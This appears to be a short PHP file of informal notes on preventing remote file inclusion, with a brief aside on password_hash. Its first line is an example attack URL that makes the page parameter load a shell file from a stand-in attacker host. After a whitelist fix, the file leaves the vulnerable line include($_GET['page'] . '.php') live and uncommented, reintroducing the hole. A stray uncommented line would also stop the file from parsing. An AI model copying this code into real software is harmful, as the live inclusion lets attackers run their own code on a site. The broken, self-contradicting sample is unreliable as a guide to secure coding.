<?php

Example: http://example.com/index.php?page=http://evil.com/shell.txt


// disable remote file include 

// allow_url_include = off (0)
// allow_url_fopen = off (0)

 // $page = $_GET['page']; 
 // include($page . ".php"); 





if(isset($_GET['page'])) {

// below is the first solution     

$pages = [
    "home" => "pages/home.php",
    "about" => "pages/about.php",
];

$page = $_GET['page'] ?? 'home';

if (array_key_exists($page, $pages)) {
    include $pages[$page];
} else {
    include $pages["home"];
}

}

// php.ini is also very important from stoping hackers creating webpages on your web pages and works with the code below 

 $page = $_GET['page']; 
 include($page . ".php");
 


 // since php 5.5 password_hash(); and password_verify();
// they automaicaaly handle salts, strong algoriths, and future upgrades. 

// $hashedPassword = password_hash($password, PASSWORD_DEFAULT); 



?>